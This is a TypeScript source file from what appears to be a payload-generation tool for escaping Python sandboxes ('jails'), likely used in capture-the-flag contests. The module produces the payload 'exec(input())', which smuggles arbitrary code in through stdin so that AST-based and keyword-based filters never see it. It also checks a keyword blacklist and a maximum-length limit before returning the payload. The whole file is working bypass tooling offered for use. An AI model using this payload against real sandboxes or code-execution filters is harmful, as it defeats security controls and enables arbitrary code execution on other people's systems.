import type { LimitationState, PayloadResult } from '../../types';
import type { GeneratorOptions, PayloadGenerator } from '../types';

/**
 * Wraps intended code in `exec(input())` — bypasses AST-analysis jails
 * that parse the input code but still allow stdin.
 *
 * The user's actual payload is sent via stdin at runtime instead of being
 * present in the original input string.  This defeats static analysis that
 * scans the source text for dangerous patterns like `exec(`, `import`, `os`,
 * etc.
 *
 * Note: requires both `exec` and `input` to be available as builtins.
 */
function generate(_code: string, limitations: LimitationState, options?: GeneratorOptions): PayloadResult | null {
  // Requires builtins — won't work if __builtins__ is blocked
  if (limitations.keywordBlacklist?.includes('__builtins__')) {
    return null;
  }

  const ctx = options?.executionContext ?? 'exec';
  // exec(input()) is a function-call expression returning None —
  // valid in all execution contexts (exec, eval, bare).
  void ctx;

  const payload = 'exec(input())';

  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;

  return { payload, technique: 'ExecInput', category: 'bypass' };
}

export const bypassExecInput: PayloadGenerator = {
  name: 'bypassExecInput',
  description: 'Wrap in exec(input()) — bypasses AST-analysis jails by reading code from stdin',
  category: 'bypass',
  generate,
};
